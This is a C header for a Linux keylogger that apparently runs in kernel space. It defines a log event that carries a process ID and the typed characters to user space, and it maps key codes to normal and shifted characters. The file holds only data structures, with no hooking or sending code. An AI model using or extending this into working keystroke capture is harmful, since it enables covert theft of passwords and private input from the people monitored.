#ifndef KEYLOGGER_H
#define KEYLOGGER_H

#define MAX_MSG_SIZE 32  // Maximum size for a logged message

#include <linux/types.h>

// Structure for log events sent from kernel space to user space
struct log_event {
    __u32 pid;                  // PID of the process that generated the input
    char msg[MAX_MSG_SIZE];    // Logged message (typed characters)
};

// Structure to represent a key mapping (key code to character)
struct key_translation {
  unsigned int code;   // Key code (e.g., KEY_A, KEY_B, etc.)
  char normal;         // Character when no modifier is pressed
  char shifted;        // Character when Shift key is pressed
};

// Static mapping of key codes to characters (normal and shifted)
// Only includes a subset of keys: letters, digits, and a few punctuation symbols
static const struct key_translation key_map[] = {
  {KEY_A, 'a', 'A'}, {KEY_B, 'b', 'B'}, {KEY_C, 'c', 'C'},
  {KEY_D, 'd', 'D'}, {KEY_E, 'e', 'E'}, {KEY_F, 'f', 'F'},
  {KEY_G, 'g', 'G'}, {KEY_H, 'h', 'H'}, {KEY_I, 'i', 'I'},
  {KEY_J, 'j', 'J'}, {KEY_K, 'k', 'K'}, {KEY_L, 'l', 'L'},
  {KEY_M, 'm', 'M'}, {KEY_N, 'n', 'N'}, {KEY_O, 'o', 'O'},
  {KEY_P, 'p', 'P'}, {KEY_Q, 'q', 'Q'}, {KEY_R, 'r', 'R'},
  {KEY_S, 's', 'S'}, {KEY_T, 't', 'T'}, {KEY_U, 'u', 'U'},
  {KEY_V, 'v', 'V'}, {KEY_W, 'w', 'W'}, {KEY_X, 'x', 'X'},
  {KEY_Y, 'y', 'Y'}, {KEY_Z, 'z', 'Z'},
  {KEY_0, '0', '0'}, {KEY_1, '1', '1'}, {KEY_2, '2', '2'},
  {KEY_3, '3', '3'}, {KEY_4, '4', '4'}, {KEY_5, '5', '5'},
  {KEY_6, '6', '6'}, {KEY_7, '7', '7'}, {KEY_8, '8', '8'},
  {KEY_9, '9', '9'},
  {KEY_COMMA, ',', ','}, {KEY_DOT, '.', '.'}, {KEY_MINUS, '-', '-'},
  {KEY_EQUAL, '=', '='}, {KEY_SPACE, ' ', ' '}
};

#endif // KEYLOGGER_H
